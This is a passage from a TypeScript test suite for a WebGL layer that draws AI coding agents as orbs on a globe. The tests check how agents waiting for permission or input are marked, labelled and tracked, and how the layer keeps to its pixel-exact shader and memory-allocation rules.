  const places = testMap().places;
  const ahead = slotToward(places, 0, 0, -1);
  const behindSlot = slotToward(places, 0.2, 0, 1);
  const p = (slot: number): string => `c:/test/repo/file-${slot}.ts`;
  const hook = { label: 'Builder', wait: { since: NOW - 125_000, kind: 'permission' as const, tool: 'Bash' }, console: true };

  it('in view: brackets on the orb, the ? over it, and a plate that says who, what for with the tool\'s name, how long, and where it is answered', () => {
    const { fake, layer } = drawn([orb('w', 'waiting', p(ahead), hook)], { ms: 1200 });
    const words = wordsOf(fake.sprites);
    expect(words).toEqual(expect.arrayContaining(['BUILDER', 'PERMISSION: BASH', '2 MIN', 'ANSWER IN ITS TERMINAL', '?']));
    expect(layer.stats()).toMatchObject({ waiting: 1, plates: 1, edges: 0 });
    // Brackets: two tall bars either side of the orb, with serifs.
    const bars = fake.sprites.filter((s) => s.u < 0 && s.h === (ORB.size + 2) * ORB.zoom && s.w === ORB.zoom);
    expect(bars).toHaveLength(2);
    expect(bars.every((s) => s.dotted === 0)).toBe(true);
    // The plate hangs from the orb's own point of the wall, beside it, at its own size whatever the tile's scale.
    const plate = fake.sprites.filter((s) => s.kind === ANCHOR.wallOffset);
    expect(plate.length).toBeGreaterThan(40);
    expect(new Set(plate.map((s) => `${s.x},${s.y}`)).size).toBe(1);
    expect(plate[0]!.x).toBeGreaterThan(13);
  });

  it('known only from a transcript: dotted brackets, a dotted plate, no ?, and it says ABOUT and READ LATE; with no tab, it says so', () => {
    const { fake } = drawn([orb('w', 'waiting', p(ahead), { ...hook, source: 'transcript', console: false })], { ms: 1200 });
    const words = wordsOf(fake.sprites);
    expect(words).toEqual(expect.arrayContaining(['BUILDER', 'PERMISSION: BASH', 'NO TAB IN THE CONSOLE']));
    expect(words.some((w) => /^ABOUT 2 MIN\s+READ LATE$/.test(w))).toBe(true);
    expect(words).not.toContain('?');
    expect(words).not.toContain('ANSWER IN ITS TERMINAL');
    const bars = fake.sprites.filter((s) => s.u < 0 && s.h === (ORB.size + 2) * ORB.zoom && s.w === ORB.zoom);
    expect(bars.every((s) => s.dotted === 1)).toBe(true);
    // The plate's outline is dotted too.
    expect(fake.sprites.filter((s) => s.kind === ANCHOR.wallOffset && s.u < 0 && s.dotted === 1).length).toBeGreaterThanOrEqual(4);
  });

  it('the ? is lit for half of every second and the brackets close in two steps; nothing about it changes faster than that', () => {
    const d = drawn([orb('w', 'waiting', p(ahead), hook)], { ms: 0 });
    const frames: { q: boolean; gap: number }[] = [];
    for (let t = FRAME; t < 5000; t += FRAME) {
      d.fake.reset();
      d.layer.draw(d.frame, DRIVE, clockOf(t));
      const bars = d.fake.sprites.filter((s) => s.u < 0 && s.h === (ORB.size + 2) * ORB.zoom && s.w === ORB.zoom).map((s) => s.x).sort((a, b) => a - b);
      frames.push({ q: wordsOf(d.fake.sprites).includes('?'), gap: bars.length === 2 ? bars[1]! - bars[0]! : -1 });
    }
    let flips = 0;
    for (let i = 1; i < frames.length; i++) if (frames[i]!.q !== frames[i - 1]!.q) flips++;
    // Five seconds: five flashes at most.
    expect(flips).toBeLessThanOrEqual(10);
    expect(flips).toBeGreaterThanOrEqual(8);
    // The brackets: wider at first, then closed, and then they never move again.
    const gaps = frames.map((f) => f.gap);
    expect(new Set(gaps.slice(0, 12)).size).toBeGreaterThanOrEqual(2);
    expect(gaps[0]!).toBeGreaterThan(gaps[gaps.length - 1]!);
    expect(new Set(gaps.slice(12)).size).toBe(1);
  });

  it('BEHIND HIM: no plate on a wall he cannot see; a mark at the edge of the view, an arrow along the shortest turn, what, how long and who', () => {
    const { fake, layer } = drawn([orb('w', 'waiting', p(behindSlot), hook)], { ms: 1200 });
    expect(layer.stats()).toMatchObject({ waiting: 1, plates: 0, edges: 1 });
    const words = wordsOf(fake.sprites);
    // The ? stands in the mark's corner, on its first line.
    expect(words.some((w) => /^PERMISSION: BASH\s+\?$/.test(w))).toBe(true);
    expect(words.some((w) => /^2 MIN\s+BUILDER$/.test(w))).toBe(true);
    const A = AGENT_ATLAS;
    const arrows = fake.sprites.filter((s) => s.v === A.arrowY && s.u >= A.arrowX && s.u < A.arrowX + 8 * A.arrowPitch && s.w === A.arrow * s.scale);
    expect(arrows).toHaveLength(1);
    expect(arrows[0]!.kind).toBe(ANCHOR.screen);
    // The slot is behind and to the body's +x; inside, the wall is seen mirrored, so on the canvas it is to the LEFT: turn left.
    const dir = (arrows[0]!.u - A.arrowX) / A.arrowPitch;
    expect(dir).toBe(4);
    // At the left edge of the picture, with its hallmark.
    expect(arrows[0]!.ax + arrows[0]!.x).toBeLessThan(60);
    expect(ofBitmap(fake.sprites, A.hallX + 3 * A.hallPitch, A.hallY).some((s) => s.kind === ANCHOR.screen)).toBe(true);
    // The whole mark is on the picture.
    for (const s of fake.sprites.filter((q) => q.kind === ANCHOR.screen)) {
      expect(s.ax + s.x + s.ox).toBeGreaterThanOrEqual(0);
      expect(s.ax + s.x + s.ox + s.w).toBeLessThanOrEqual(960);
      expect(s.ay + s.y + s.oy).toBeGreaterThanOrEqual(0);
      expect(s.ay + s.y + s.oy + s.h).toBeLessThanOrEqual(540);
    }
  });

  it('turn the globe and the mark follows: the same agent, once it is in view, has its plate and no mark at the edge', () => {
    const d = drawn([orb('w', 'waiting', p(behindSlot), hook)], { ms: 600 });
    expect(d.layer.stats().edges).toBe(1);
    // Half a turn about the vertical: what was behind is ahead.
    const turned = { ...d.frame, rot: new Float32Array([-1, 0, 0, 0, 1, 0, 0, 0, -1]) };
    d.fake.reset();
    d.layer.draw(turned, DRIVE, clockOf(d.t + FRAME));
    expect(d.layer.stats()).toMatchObject({ plates: 1, edges: 0 });
  });

  it('many waiting out of view: a mark for each of the first four, none on another, and the rest COUNTED, never dropped', () => {
    const dirs: [number, number, number][] = [[0.3, 0, 1], [-0.3, 0, 1], [0, 0.4, 1], [0, -0.4, 1], [0.2, 0.2, 1], [-0.2, -0.2, 1], [0.1, -0.3, 1]];
    const { fake, layer } = drawn(dirs.map((d, i) => orb(`w${i}`, 'waiting', p(slotToward(places, ...d)), { ...hook, label: `Agent ${i}` })), { ms: 1200 });
    expect(layer.stats()).toMatchObject({ waiting: 7, edges: EDGE_MARKS, plates: 0 });
    expect(wordsOf(fake.sprites)).toContain('+3 MORE WAITING');
    const A = AGENT_ATLAS;
    const marks = fake.sprites.filter((s) => s.v === A.hallY && s.kind === ANCHOR.screen);
    expect(marks).toHaveLength(EDGE_MARKS);
    // The plates the hallmarks sit in: the first sprite written from each anchor.
    const boxes = [...new Set(marks.map((s) => `${s.ax},${s.ay}`))].map((key) => fake.sprites.find((s) => s.kind === ANCHOR.screen && `${s.ax},${s.ay}` === key && s.knock > 0.5)!);
    expect(boxes).toHaveLength(EDGE_MARKS);
    for (let i = 0; i < boxes.length; i++) for (let j = 0; j < i; j++) {
      const a = boxes[i]!, b = boxes[j]!;
      expect(a.ax + a.w <= b.ax || b.ax + b.w <= a.ax || a.ay + a.h <= b.ay || b.ay + b.h <= a.ay, `${i} on ${j}`).toBe(true);
    }
    expect(WAIT_PLATES).toBeGreaterThanOrEqual(EDGE_MARKS);
  });

  it('a waiting agent with no known place is marked where it rests, in the rank', () => {
    const { fake, layer } = drawn([orb('w', 'waiting', undefined, { ...hook, wait: { since: NOW - 22_000, kind: 'input' } })], { ms: 1200 });
    expect(layer.stats()).toMatchObject({ waiting: 1, plates: 1, edges: 0, ranked: 1 });
    expect(wordsOf(fake.sprites)).toEqual(expect.arrayContaining(['BUILDER', 'YOUR TURN', '22 S', 'NO KNOWN PLACE']));
    // Its plate stands OVER the rank: clear of the orbs resting beside it.
    const plate = fake.sprites.find((s) => s.kind === ANCHOR.screen && s.knock > 0.5 && s.w > 100 && s.oy > 0)!;
    const ring = fake.sprites.find((s) => s.kind === ANCHOR.screen && s.v === AGENT_ATLAS.ringY && s.u < ringU(RING.disc))!;
    expect(plate.ay + plate.y + plate.oy).toBeGreaterThanOrEqual(ring.ay + ring.y + ring.h);
  });

  it('nothing it writes is an answer: no word of approval or refusal is ever on the picture', () => {
    const all = [
      drawn([orb('w', 'waiting', p(ahead), hook)], { ms: 1200 }),
      drawn([orb('w', 'waiting', p(behindSlot), hook)], { ms: 1200 }),
      drawn([orb('w', 'waiting', p(ahead), { ...hook, source: 'transcript', console: false, wait: { since: NOW, kind: 'question' } })], { ms: 1200 }),
      drawn([orb('w', 'waiting', undefined, { ...hook, wait: { since: NOW, kind: 'unknown' } })], { ms: 1200 })
    ].flatMap((d) => wordsOf(d.fake.sprites));
    expect(all.length).toBeGreaterThan(10);
    for (const line of all) expect(line, line).not.toMatch(/\b(APPROVE|ALLOW|DENY|REJECT|YES|ACCEPT|GRANT|SEND|TYPE|PRESS|CLICK|TAP)\b/);
  });

  it('a pointer finds the orb, and a mark at the edge answers for the agent it points to; the next waiting agent can be stepped to', () => {
    const d = drawn([orb('w', 'waiting', p(behindSlot), hook), orb('v', 'waiting', p(ahead), hook), orb('a', 'idle', p(slotToward(places, 0.4, 0.3, -1)))], { ms: 1200 });
    const at = new Float64Array(2);
    // The one ahead is in view: found a little above its place (it stands on its trunk).
    expect(d.layer.where(1, at)).toBe(true);
    expect(d.layer.pick(at[0]!, at[1]! + (2 * (ORB.rise + 13)) / 540)).toBe(1);
    expect(d.layer.where(0, at)).toBe(false);
    // The mark at the edge: find it from what was written.
    const mark = d.fake.sprites.find((s) => s.kind === ANCHOR.screen && s.knock > 0.5 && s.w > 100)!;
    expect(d.layer.pick(((mark.ax + mark.w / 2) / 960) * 2 - 1, ((mark.ay + mark.h / 2) / 540) * 2 - 1)).toBe(0);
    expect(d.layer.pick(0.95, -0.95)).toBe(-1);
    expect([d.layer.waitingAfter(-1), d.layer.waitingAfter(0), d.layer.waitingAfter(1)]).toEqual([0, 1, 0]);
  });

  it('how long it has waited counts up on the wall clock, read now and then and carried by the simulation\'s between', () => {
    const d = drawn([orb('w', 'waiting', p(ahead), { ...hook, wait: { since: NOW - 58_000, kind: 'input' } })], { ms: 600 });
    expect(wordsOf(d.fake.sprites)).toContain('58 S');
    let reads = 0;
    d.layer.clock = () => { reads++; return NOW + 3000; };
    let t = d.t;
    for (let i = 0; i < 120; i++) { t += FRAME; d.fake.reset(); d.layer.draw(d.frame, DRIVE, clockOf(t)); }
    // Two seconds of frames: the clock was read a handful of times, not a hundred and twenty.
    expect(reads).toBeGreaterThanOrEqual(2);
    expect(reads).toBeLessThanOrEqual(6);
    expect(wordsOf(d.fake.sprites)).toContain('1 MIN');
  });
});

describe('the layer: pixel rules, and the frame budget\'s other half', () => {
  it('its shaders read whole texels and put out light: no filter, no blend of two texels, no colour', () => {
    const { sprite, dash } = AGENT_PROGRAMS;
    expect(sprite.fragment).toContain('texelFetch(uAtlas');
    for (const program of [sprite, dash]) {
      for (const banned of ['texture(', 'mix(', 'smoothstep(', 'fwidth', 'dFdx', 'blur', 'uPalette']) expect(program.fragment, banned).not.toContain(banned);
    }
    expect(sprite.fragment).toContain('o = vec4(i, i, i, vInk.y);');
    expect(dash.fragment).toContain('o = vDark > 0.5 ? vec4(0.0, 0.0, 0.0, 0.90) : vec4(vI, vI, vI, 0.0);');
    // The way in and out, and every coverage, is the ordered matrix: never a fade.
    expect(sprite.fragment).toContain('if (cover < 1.0 && bayer(ivec2(gl_FragCoord.xy)) >= cover) discard;');
    expect(dash.fragment).toContain('if (uAlpha < 1.0 && bayer(ivec2(gl_FragCoord.xy)) >= uAlpha) discard;');
    const source = readFileSync('src/renderer/hologram/agents-layer.ts', 'utf8');
    expect(source).not.toMatch(/gl\.LINEAR/);
    expect(source.match(/gl\.NEAREST/g)?.length).toBe(2);
    expect(source).not.toMatch(/fillText|getContext\('2d'/);
    // A dash is a line between two pixel centres.
    expect(dash.vertex).toContain('gl_Position = vec4((px + 0.5) / uTarget * 2.0 - 1.0, 0.0, 1.0);');
  });

  it('puts a sprite exactly where the globe\'s camera program puts the surface: the same lines; and at the scale of the tile there, from the same table', () => {
    const cam = GLOBE_PROGRAMS.globeCam.vertex;
    for (const program of [AGENT_PROGRAMS.sprite, AGENT_PROGRAMS.dash]) {
      for (const line of [
        'float lat = asin(clamp(q.y, -1.0, 1.0));',
        'float bandF = (abs(lat) / 1.5707963) * 8.0;',
        'int b0 = int(clamp(floor(bandF), 0.0, 7.0));',
        'int b1 = int(clamp(floor(bandF) + 1.0, 0.0, 7.0));',
        'float h = mix(uBands[b0], uBands[b1], fract(bandF));',
        'vec3 nv = uRot * q;',
        'p.xz *= 1.0 + 0.24 * h;',
        'p.y *= 1.0 + 0.16 * uRms;',
        'vec4 clip = uViewProj * vec4(v, 1.0);'
      ]) {
        expect(cam, line).toContain(line);
        expect(program.vertex, line).toContain(line);
      }
      // The flip first, then the displacement sampled at the flipped position, as the camera program and the tiles do.
      expect(program.vertex).toContain('q.x *= uCam.x;');
      expect(program.vertex).toContain('vec3 p = q * (1.0 + orbDisplace(q, nv));');
      expect(program.vertex).toContain('vec3 v = (uRot * p) * uCam.y;');
      expect(program.vertex).toContain(`float scale = pitch < ${TIER.tile} ? 1.0 : clamp(floor(pitch / ${TIER.step}), 1.0, ${TIER.maxScale}.0);`);
      for (const name of program.uniforms) expect(`${program.vertex}\n${program.fragment}`, name).toMatch(new RegExp(`uniform [\\w ]+ ${name}[;\\[]`));
    }
    // The tiles' own level of detail, word for word.
    const tiles = readFileSync('src/renderer/hologram/world-layer.ts', 'utf8');
    expect(tiles).toContain('float pitch = (uPitchPx * uCam.y / w) * min(facing * dist / w, 1.0);');
    expect(AGENT_PROGRAMS.sprite.vertex).toContain('float pitch = (uPitchPx * uCam.y / w) * min(facing * dist / w, 1.0);');
    // Snapped to the pixel grid before any offset is added.
    expect(AGENT_PROGRAMS.sprite.vertex).toContain('return vec4(floor((clip.xy / max(clip.w, 1e-6) * 0.5 + 0.5) * uTarget), clip.w, scale);');
  });

  it('a frame of it allocates nothing: thirty-two orbs, three waiting, some travelling, twenty thousand frames', () => {
    const fake = fakeGl(false);
    const layer = new AgentsLayer(fake.gl);
    const { snapshot, places } = testMap();
    layer.clock = () => NOW;
    layer.setSnapshot(snapshot);
    const w = { wait: { since: NOW - 95_000, kind: 'permission' as const, tool: 'Bash' }, console: true };
    const make = (k: number): AgentOrb[] => Array.from({ length: AGENTS_MAX }, (_, i) => {
      if (i === 0) return orb('w0', 'waiting', `c:/test/repo/file-${slotToward(places, 0, 0, -1)}.ts`, w);
      if (i === 1) return orb('w1', 'waiting', `c:/test/repo/file-${slotToward(places, 0.2, 0, 1)}.ts`, { ...w, source: 'transcript' });
      if (i === 2) return orb('w2', 'waiting', undefined, w);
      if (i < 6) return orb(`r${i}`, 'idle', undefined);
      return orb(`s${i}`, AGENT_STATES[i % 5 === 2 ? 0 : i % 5]!, `c:/test/repo/file-${(i * 131 + (i % 4 === 0 ? k * 977 : 0)) % 4096}.ts`, { source: i % 3 ? 'hook' : 'transcript' });
    });
    const reports = [report(make(0)), report(make(1)), report(make(2)), report(make(3))];
    const frame = insideFrame();
    const sim = { time: 0 };
    layer.setReport(reports[0]!, sim);
    const moved = heapMoved(20_000, (i) => {
      sim.time += FRAME;
      layer.draw(frame, DRIVE, sim);
    });
    expect(layer.stats().sprites).toBeGreaterThan(300);
    expect(layer.stats().dropped).toBe(0);
    // One 16-byte number a frame would be 320 KB a batch.
    expect(moved).toBeLessThan(48 * 1024);
    // With some of them on the move (a report is an event, and may allocate; the frames after it may not).
    let n = 0;
    const busy = heapMoved(2400, (i) => {
      if (i % 600 === 0) layer.setReport(reports[++n % reports.length]!, sim);
      sim.time += FRAME;
      layer.draw(frame, DRIVE, sim);
    });
    // Four reports a batch, each a few kilobytes of strings and events: far under one number a frame.
    expect(busy).toBeLessThan(96 * 1024);
  });

  it('thirty-two orbs, every one waiting, fit in what it may write: nothing is dropped', () => {
    const { snapshot, places } = testMap();
    const fake = fakeGl();
    const layer = new AgentsLayer(fake.gl);
    layer.clock = () => NOW;
    layer.setSnapshot(snapshot);
    const w = { label: 'A long name for an agent', wait: { since: NOW - 95_000, kind: 'permission' as const, tool: 'mcp__server__a_long_tool_name' }, console: true };
    layer.setReport(report(Array.from({ length: AGENTS_MAX }, (_, i) => orb(`w${i}`, 'waiting', `c:/test/repo/file-${slotToward(places, Math.cos(i), Math.sin(i * 1.7), i % 3 ? -1 : 1)}.ts`, w))), { time: 0 });
    for (let t = 0; t < 1500; t += FRAME) { fake.reset(); layer.draw(insideFrame(), DRIVE, { time: t }); }
    const stats = layer.stats();
    expect(stats.dropped).toBe(0);
    expect(stats.plates).toBeLessThanOrEqual(WAIT_PLATES);
    expect(stats.edges).toBeLessThanOrEqual(EDGE_MARKS);
    expect(stats.sprites).toBeLessThan(4096);
  });
});
